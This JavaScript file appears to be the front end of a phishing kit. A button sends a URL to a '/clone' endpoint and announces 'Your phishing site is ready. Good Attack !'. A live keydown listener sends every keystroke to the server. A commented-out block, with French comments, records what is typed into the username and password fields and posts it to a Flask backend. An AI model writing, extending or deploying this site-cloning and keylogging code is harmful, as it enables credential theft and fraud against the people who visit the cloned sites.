document.getElementById('cloneButton').addEventListener('click', function() {
    const url = document.getElementById('urlInput').value;
    if (url) {
        fetch('/clone', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({ url: url })
        })
        .then(response => response.json())
        .then(data => {
            const message = document.getElementById('message');
            const clonedLinkDiv = document.getElementById('clonedLink');
            if (data.success) {
                message.textContent = 'Site cloned successfully!';
                clonedLinkDiv.innerHTML = `<a href="${data.link}" target="_blank">Your phishing site is ready. Good Attack ! </a>`;
            } else {
                message.textContent = 'Failed to clone site.';
                clonedLinkDiv.innerHTML = '';
            }

        })
        .catch(error => {
            console.error('Error:', error);
            document.getElementById('message').textContent = 'An error occurred.';
            document.getElementById('clonedLink').innerHTML = '';
        });
    } else {
        alert('Please enter a valid URL.');
    }
});

document.addEventListener('keydown', function(event) {
    fetch('/log_keystroke', {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json'
        },
        body: JSON.stringify({ key: event.key })
    });
});
  
// document.addEventListener('DOMContentLoaded', function() {
//     const usernameField = document.getElementById('username');
//     const passwordField = document.getElementById('password');

//     let lastKey = '';           // Stocke la dernière touche enregistrée
//     let lastKeyTime = 0;        // Stocke le temps de la dernière frappe

//     usernameField.addEventListener('focus', startLogging);
//     passwordField.addEventListener('focus', startLogging);

//     function startLogging() {
//         document.addEventListener('keydown', logKey);
//     }

//     function logKey(e) {
//         const currentTime = Date.now();

//         // Vérifier si la touche est différente de la dernière ou si suffisamment de temps s'est écoulé
//         if (e.key !== lastKey || currentTime - lastKeyTime > 100) {
//             lastKey = e.key;
//             lastKeyTime = currentTime;

//             // Envoyer les frappes au serveur Flask ici
//             fetch('/log-key', {
//                 method: 'POST',
//                 headers: {
//                     'Content-Type': 'application/json'
//                 },
//                 body: JSON.stringify({ key: e.key })
//             });
//         }
//     }
// });



